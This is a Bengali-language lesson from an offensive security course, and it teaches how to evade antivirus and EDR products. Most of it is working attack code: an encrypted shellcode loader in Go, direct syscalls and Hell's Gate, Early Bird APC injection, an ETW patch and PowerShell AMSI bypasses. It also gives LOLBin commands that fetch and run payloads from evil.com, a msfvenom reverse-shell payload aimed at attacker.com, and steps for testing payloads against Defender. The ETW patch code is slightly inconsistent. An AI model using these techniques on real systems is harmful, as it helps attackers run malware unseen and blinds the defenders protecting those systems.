# ক্লাস ১০: AV/EDR Evasion — Advanced Bypass Techniques 👻

> **লেভেল:** Elite | **প্রয়োজনীয় জ্ঞান:** Windows Internals, C/Go, Malware basics

---

## 🎯 এই ক্লাসে যা শিখবেন

- AV (Antivirus) vs EDR পার্থক্য
- Signature-based detection bypass
- Behavioral detection bypass
- AMSI/ETW bypass
- Syscall obfuscation (Direct/Indirect Syscalls)
- Shellcode obfuscation ও encryption

---

## ১. AV vs EDR পার্থক্য

```
AV (Antivirus):
├── Signature-based: known malware hash compare
├── Heuristic: suspicious behavior patterns
├── File scanning
└── Basic process monitoring

EDR (Endpoint Detection & Response):
├── Behavioral analytics (MITRE ATT&CK mapping)
├── User & Entity Behavior Analytics (UEBA)
├── Memory scanning (live)
├── Kernel driver (hooks, callbacks)
├── Telemetry → SIEM (central analysis)
└── Examples: CrowdStrike Falcon, SentinelOne, Carbon Black

Detection Methods:
├── Static: file content/hash scan
├── Dynamic: execution behavior monitor
├── Memory: runtime scanning
├── Network: C2 traffic detection
└── Cloud: ML-based anomaly detection
```

---

## ২. Signature Bypass — Shellcode Encryption

```go
// shellcode_encrypt.go — XOR + AES encrypted shellcode loader
package main

import (
    "crypto/aes"
    "crypto/cipher"
    "encoding/hex"
    "syscall"
    "unsafe"
)

// msfvenom shellcode (example — calc.exe popup)
// msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o calc.bin
// then: xxd -i calc.bin → hex bytes
var encryptedShellcode = []byte{
    // AES encrypted shellcode bytes — static analysis এ clean!
    0x8a, 0x3f, 0x1c, 0x2d, /*...*/
}

var aesKey = []byte("16-byte-key-here")  // 16 bytes

func decryptShellcode(enc []byte, key []byte) []byte {
    block, _ := aes.NewCipher(key)
    gcm, _ := cipher.NewGCM(block)
    nonceSize := gcm.NonceSize()
    nonce, ciphertext := enc[:nonceSize], enc[nonceSize:]
    decrypted, _ := gcm.Open(nil, nonce, ciphertext, nil)
    return decrypted
}

func executeShellcode(shellcode []byte) {
    // Windows syscalls ব্যবহার করুন (WinAPI এর বদলে)
    kernel32 := syscall.NewLazyDLL("kernel32.dll")

    virtualAlloc := kernel32.NewProc("VirtualAlloc")
    virtualProtect := kernel32.NewProc("VirtualProtect")

    // Memory allocate করুন
    addr, _, _ := virtualAlloc.Call(
        0, uintptr(len(shellcode)),
        0x3000, 0x40, // MEM_COMMIT|MEM_RESERVE, PAGE_EXECUTE_READWRITE
    )

    // Shellcode copy করুন
    copy((*[1 << 30]byte)(unsafe.Pointer(addr))[:], shellcode)

    // Execute করুন
    var oldProtect uint32
    virtualProtect.Call(addr, uintptr(len(shellcode)), 0x20, uintptr(unsafe.Pointer(&oldProtect)))

    // Thread তৈরি করে shellcode চালান
    createThread := kernel32.NewProc("CreateThread")
    handle, _, _ := createThread.Call(0, 0, addr, 0, 0, 0)
    syscall.WaitForSingleObject(syscall.Handle(handle), 0xFFFFFFFF)
}

func main() {
    shellcode := decryptShellcode(encryptedShellcode, aesKey)
    executeShellcode(shellcode)
}
```

---

## ৩. Direct Syscalls — API Hooking Bypass

```
কেন Direct Syscall?
EDR গুলো ntdll.dll এর functions hook করে (user-mode hooking)।
NtAllocateVirtualMemory, NtWriteVirtualMemory হুক করা থাকে।

Direct Syscall = syscall number (SSN) সরাসরি ব্যবহার।
ntdll.dll এর হুক বাইপাস হয়!

পদ্ধতি:
1. ntdll.dll পড়ুন → function এর SSN (syscall number) খুঁজুন
2. নিজের assembly তে syscall instruction লিখুন
3. EDR এর hook যায় bypass!
```

```c
// direct_syscall.c — Windows Direct Syscall example
#include <windows.h>

// NtAllocateVirtualMemory syscall (Windows 10/11)
// SSN = 0x0018 (version অনুযায়ী ভিন্ন!)
EXTERN_C NTSTATUS NtAllocateVirtualMemory(
    HANDLE ProcessHandle,
    PVOID *BaseAddress,
    ULONG_PTR ZeroBits,
    PSIZE_T RegionSize,
    ULONG AllocationType,
    ULONG Protect
);

// Assembly implementation (syscall.asm):
/*
NtAllocateVirtualMemory PROC
    mov r10, rcx        ; syscall convention
    mov eax, 0018h      ; SSN (NtAllocateVirtualMemory)
    syscall             ; kernel mode!
    ret
NtAllocateVirtualMemory ENDP
*/

void execute_with_direct_syscall() {
    LPVOID base = NULL;
    SIZE_T size = 0x1000;

    // Direct syscall — ntdll.dll বাইপাস!
    NtAllocateVirtualMemory(
        (HANDLE)-1,   // current process
        &base, 0, &size,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_EXECUTE_READWRITE
    );

    // shellcode লিখুন ও execute করুন...
}
```

### Dynamic SSN Resolution (Hell's Gate)

```c
// Hell's Gate — runtime এ SSN resolve করুন
// ntdll.dll থেকে syscall number বের করুন dynamically

WORD getSyscallNumber(LPCSTR funcName) {
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    BYTE *funcAddr = (BYTE*)GetProcAddress(ntdll, funcName);

    // Function এর assembly দেখুন:
    // mov r10, rcx   (4C 8B D1)
    // mov eax, XXXX  (B8 XX XX 00 00) ← SSN এখানে!

    if (funcAddr[0] == 0x4C && funcAddr[1] == 0x8B &&
        funcAddr[2] == 0xD1 && funcAddr[3] == 0xB8) {
        return *(WORD*)(funcAddr + 4);  // SSN!
    }

    // Hooked? → up/down এ পরের unhookled function খুঁজুন
    // (Halos Gate technique)
    return 0;
}
```

---

## ৪. Process Injection — Evasion-Focused

```c
// Early Bird APC Injection — EDR bypass
// Process শুরুর আগেই shellcode inject করুন
// EDR typically main thread এর পরে monitor করে

void early_bird_injection(LPSTR target_process) {
    STARTUPINFOA si = {};
    PROCESS_INFORMATION pi;

    // Target process SUSPENDED শুরু করুন:
    CreateProcessA(target_process, NULL, NULL, NULL,
        FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi);

    // Shellcode allocate করুন target process এ:
    LPVOID sc_mem = VirtualAllocEx(pi.hProcess, NULL, shellcode_len,
        MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    WriteProcessMemory(pi.hProcess, sc_mem, shellcode, shellcode_len, NULL);

    // Main thread এর APC queue তে shellcode দিন:
    QueueUserAPC((PAPCFUNC)sc_mem, pi.hThread, 0);

    // Resume → immediately APC fires (before EDR hooks fully in)!
    ResumeThread(pi.hThread);
}
```

---

## ৫. ETW (Event Tracing for Windows) Bypass

```c
// ETW = Windows এর logging system
// EDR ETW দিয়ে .NET, PowerShell, WMI monitor করে
// ETW patch করলে → blind!

void patch_etw() {
    // ntdll!EtwEventWrite → first byte patch করুন (xor eax,eax ; ret)
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    FARPROC etwWrite = GetProcAddress(ntdll, "EtwEventWrite");

    DWORD oldProtect;
    VirtualProtect(etwWrite, 1, PAGE_EXECUTE_READWRITE, &oldProtect);

    // Patch: ret (0xC3) — function immediately returns without logging
    *(BYTE*)etwWrite = 0x48;  // xor rax, rax
    *((BYTE*)etwWrite + 1) = 0x31;
    *((BYTE*)etwWrite + 2) = 0xC0;
    *((BYTE*)etwWrite + 3) = 0xC3;  // ret

    VirtualProtect(etwWrite, 1, oldProtect, &oldProtect);
}
```

---

## ৬. AMSI Bypass (Multiple Methods)

```powershell
# Method 1: Reflection (.NET)
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'
).GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Method 2: Memory patch (amsi.dll AmsiScanBuffer function)
# Direct bypass amsi.dll এর scan function
$a = [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
$b = $a.GetField('amsiContext', [Reflection.BindingFlags]'NonPublic,Static')
$c = $b.GetValue($null)
[Runtime.InteropServices.Marshal]::WriteByte($c, 0x00)

# Method 3: COM Object (newer approach)
# ScriptBlock invocation এড়ানো

# Persistence + AMSI bypass scripts:
# Check: amsi.fail website → latest bypasses
```

---

## ৭. Payload Delivery — Living Off The Land (LOLBins)

```powershell
# LOLBins = Windows built-in tools ব্যবহার
# AV/EDR কে সন্দেহ করানো কঠিন কারণ এগুলো legitimate tools

# ──────── Certutil ─────────────────────────────────────
# Base64 encoded payload download + decode:
certutil.exe -urlcache -split -f https://evil.com/payload.b64 payload.b64
certutil.exe -decode payload.b64 payload.exe

# ──────── Regsvr32 (squiblydoo) ─────────────────────────
# Application Control Bypass (AppLocker):
regsvr32.exe /s /n /u /i:https://evil.com/payload.sct scrobj.dll

# ──────── MSHTA ─────────────────────────────────────────
mshta.exe https://evil.com/payload.hta

# ──────── BitsAdmin ─────────────────────────────────────
bitsadmin /transfer myJob /download /priority normal ^
  https://evil.com/payload.exe C:\Windows\Temp\payload.exe

# ──────── WMI ────────────────────────────────────────────
# Remote code execution:
wmic /node:target-ip process call create "cmd.exe /c calc.exe"

# ──────── PowerShell Fileless ─────────────────────────────
# Disk এ কিছু না লিখে memory তে run
powershell -w hidden -nop -ep bypass -c "IEX (New-Object Net.WebClient).DownloadString('https://evil.com/payload.ps1')"
```

---

## ৮. Obfuscation Tools ও Techniques

```bash
# Shellcode obfuscation:

# 1. Donut — EXE/DLL → shellcode (position independent)
# github.com/TheWover/donut
donut -f 1 -a 2 -o shellcode.bin payload.exe

# 2. Shikata-ga-nai encoder (Metasploit):
msfvenom -p windows/x64/meterpreter/reverse_https \
  LHOST=attacker.com LPORT=443 \
  -e x64/xor_dynamic \
  -i 5 -f raw -o encoded_payload.bin

# 3. Custom encoder — Go দিয়ে:
func encodeShellcode(sc []byte, key byte) []byte {
    encoded := make([]byte, len(sc))
    for i, b := range sc {
        encoded[i] = b ^ key ^ byte(i)  // rolling XOR
    }
    return encoded
}

# 4. Scarecrow — EDR bypass focused:
# github.com/optiv/ScareCrow
ScareCrow -I payload.bin -Loader StartupInfo -domain microsoft.com -O payload.exe

# 5. Nimcrypt2 — Nim language shellcode loader:
# github.com/icyguider/Nimcrypt2
python3 nimcrypt.py -f shellcode.bin -e aes -p shinjectself
```

---

## ৯. Detection Evasion Testing

```bash
# নিজের payload test করুন:

# VirusTotal (ব্যবহার সতর্কে — samples shared হয়!)
# অথবা:

# 1. Antiscan.me — সাইটে submit করুন (private)
# 2. হাতে test: Windows Defender দিয়ে
#    PowerShell: Invoke-Expression 'malware.exe'

# 3. Defender তে AMSI test:
# 'AMSI Test Sample: 7E72C3CE-861B-4339-8740-0DE8A8AEA974'
# এই string AV trigger করে

# 4. Real EDR test environment:
# - CrowdStrike Falcon Trial
# - SentinelOne trial
# - হাতে test করুন → detection কি হচ্ছে?

# 5. ThreatCheck (github.com/rasta-mouse/ThreatCheck):
# কোন byte trigger করছে খুঁজুন:
ThreatCheck.exe -f payload.exe -e Defender
```

---

## ✅ চেকলিস্ট

- [ ] AV vs EDR পার্থক্য স্পষ্টভাবে বুঝি
- [ ] Shellcode AES encrypt করে load করেছি
- [ ] Direct syscall concept বুঝি
- [ ] SSN dynamically resolve করতে পারি
- [ ] ETW patch করেছি (ল্যাবে)
- [ ] AMSI bypass কমপক্ষে ২টি method বুঝি
- [ ] LOLBin দিয়ে payload deliver করেছি
- [ ] Donut দিয়ে shellcode তৈরি করেছি

---

[⬅️ Class 09: C2 Development](class-09.md) | [🏠 হোম](README.md) | [➡️ Class 11: Advanced Web Exploitation](class-11.md)
